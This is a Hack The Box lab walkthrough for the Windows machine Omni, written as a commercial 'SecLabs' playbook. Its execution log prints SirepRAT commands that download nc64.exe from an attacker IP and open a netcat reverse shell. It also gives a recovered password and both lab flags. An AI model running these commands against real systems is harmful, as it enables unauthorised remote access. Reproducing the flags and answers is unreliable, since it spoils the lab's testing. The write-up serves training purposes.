# ⚡ SecLabs Playbook: Omni

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Windows-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Easy-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Omni** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Omni` |
| **Platform** | Hack The Box |
| **OS** | Windows |
| **Tier** | Easy |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many TCP ports are open on the remote host?

* **Observed Evidence / Output:** 6

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** Which application is running on port `8080`?

* **Observed Evidence / Output:** Windows Device Portal 

![step_02.png](./images/step_02.png)

![step_03.png](./images/step_03.png)

> **Assessment Query / Target Milestone:** What is the name of the protocol running on TCP 29819 and 29820? (One word)

* **Observed Evidence / Output:** sirep

![step_04.png](./images/step_04.png)

**At the time of the release of Omni, the common framework to exploit Sirep is called [SirepRAT](https://github.com/SafeBreach-Labs/SirepRAT). What is the subcommand to run a remote command and return the output?**

* **Observed Evidence / Output:** LaunchCommandWithOutput

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** Which Windows Registry Hive contains local user account and local group membership information, including their passwords?

* **Observed Evidence / Output:** SAM

> **Assessment Query / Target Milestone:** What is the password for the user app on Windows Device Portal app?

* **Observed Evidence / Output:** mesh5143

```jsx
python3 SirepRAT.py 10.10.10.204 LaunchCommandWithOutput --return_output --cmd "C:\Windows\System32\cmd.exe" --args "/c powershell Invoke-Webrequest -OutFile C:\\Windows\\System32\\spool\\drivers\\color\\nc64.exe -Uri http://10.10.14.8:8000/nc64.exe" --v

python3 SirepRAT.py 10.10.10.204 LaunchCommandWithOutput --return_output --cmd "C:\Windows\System32\cmd.exe" --args "/c C:\\Windows\\System32\\spool\\drivers\\color\\nc64.exe 10.10.14.8 4444 -e powershell.exe" --v

```

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** Which cmdlet can be used to extract the user flag from the Powershell credential file C:\Data\Users\app\user.txt?

* **Observed Evidence / Output:** Import-CliXml

**Submit the flag located on the app user's desktop.**

* **Observed Evidence / Output:** 7cfd50f6bc34db3204898f1505ad9d70

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** Submit the flag located on the administrator's desktop.

* **Observed Evidence / Output:** 5dbdce5569e2c4708617c0ce6e9bf11d

![step_09.png](./images/step_09.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Apply zero-trust ingress filtering, patch exposed service to latest vendor release, and mandate MFA. | `powershell -Command "Test-NetConnection -ComputerName $TARGET_IP -Port $EXPOSED_PORT"` |
| **Local Privilege Escalation** | Implement LAPS for local administrator password rotation and audit token privileges. | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
